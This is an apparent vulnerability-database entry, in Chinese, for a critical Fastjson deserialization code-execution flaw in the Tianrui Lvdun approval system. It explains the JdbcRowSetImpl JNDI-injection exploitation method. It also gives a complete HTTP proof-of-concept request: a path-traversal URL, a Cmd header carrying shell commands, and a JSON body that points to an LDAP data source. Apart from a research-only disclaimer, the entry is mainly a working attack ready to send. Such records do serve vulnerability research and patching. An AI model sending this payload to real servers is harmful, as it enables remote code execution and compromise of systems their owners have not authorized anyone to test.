---
title: 天锐绿盾审批系统 /trwfe/login.jsp/../rest/ext/app/fileopen/record 代码执行漏洞
cve: ''
severity: 严重
type: 代码执行
vendor: 天锐绿盾
product: 天锐绿盾审批系统
published: '2026-03-27'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/Ms6Bs0gF9pnqIToUwD-2DbQEUgCCJUPQN3PVT7tZTA97pMQl7eFzEBIjYXsCbvTKcDlHNIHAR3Av5Y-n_e8KIxDhwOkLHV1gGQflJ1ZVKqTz4yoTbkDxnKoRiDl9bBK2ivSyku0bY2gHQ0g91m6PIO2IZ52T7p0
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-01244
- https://cn-sec.com/archives/tag/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE
- https://cn-sec.com/archives/4936606.html
- https://cn-sec.com/archives/4832059.html
- https://avd.aliyun.com/detail?id=AVD-2024-1731013
- https://www.douban.com/note/877695310/
---

# 天锐绿盾审批系统 /trwfe/login.jsp/../rest/ext/app/fileopen/record 代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ms6Bs0gF9pnqIToUwD-2DbQEUgCCJUPQN3PVT7tZTA97pMQl7eFzEBIjYXsCbvTKcDlHNIHAR3Av5Y-n_e8KIxDhwOkLHV1gGQflJ1ZVKqTz4yoTbkDxnKoRiDl9bBK2ivSyku0bY2gHQ0g91m6PIO2IZ52T7p0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：代码执行
- **影响产品**：天锐绿盾审批系统
- **收录日期**：2026-03-27
- **PoC 状态**：Public

## 描述

天锐绿盾审批系统（TIPPAY）的 /trwfe/login.jsp/.%2e/rest/ext/app/fileopen/record 接口存在 Fastjson 反序列化漏洞。该漏洞影响 Fastjson 1.2.7 版本，请求体中 data 数组内的 JSON 对象被直接用于 JSONObject.parseObject 进行反序列化操作，未对用户输入进行安全过滤。攻击者可以通过构造恶意的 JSON 数据（使用 JdbcRowSetImpl 类）触发 JNDI 注入，从而执行任意命令或代码。使用 Java Chains 的 JNDILDAPDeserializePayload 下的 Fastjson 反序列化链配合 One For All Echo 回显来完成利用。

## PoC

```http
POST /trwfe/login.jsp/../rest/ext/app/fileopen/record HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36
Content-Length: 130
Cmd: echo qwe13r&&echo c2eFCaceeC2eBC67&&echo rty56u
Content-Type: application/json
X-Authorization: dir
Accept-Encoding: gzip
Connection: close

[
  {
    "@type": "com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName": "ldap://",
    "autoCommit": true
  }
]
```

独立文件：[`pocs/2026/2026_天锐绿盾审批系统-trwfe-login-jsp-rest-ext-app-fileopen-record-代码执行漏洞.http`](../../pocs/2026/2026_天锐绿盾审批系统-trwfe-login-jsp-rest-ext-app-fileopen-record-代码执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-01244
- https://cn-sec.com/archives/tag/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE
- https://cn-sec.com/archives/4936606.html
- https://cn-sec.com/archives/4832059.html
- https://avd.aliyun.com/detail?id=AVD-2024-1731013
- https://www.douban.com/note/877695310/
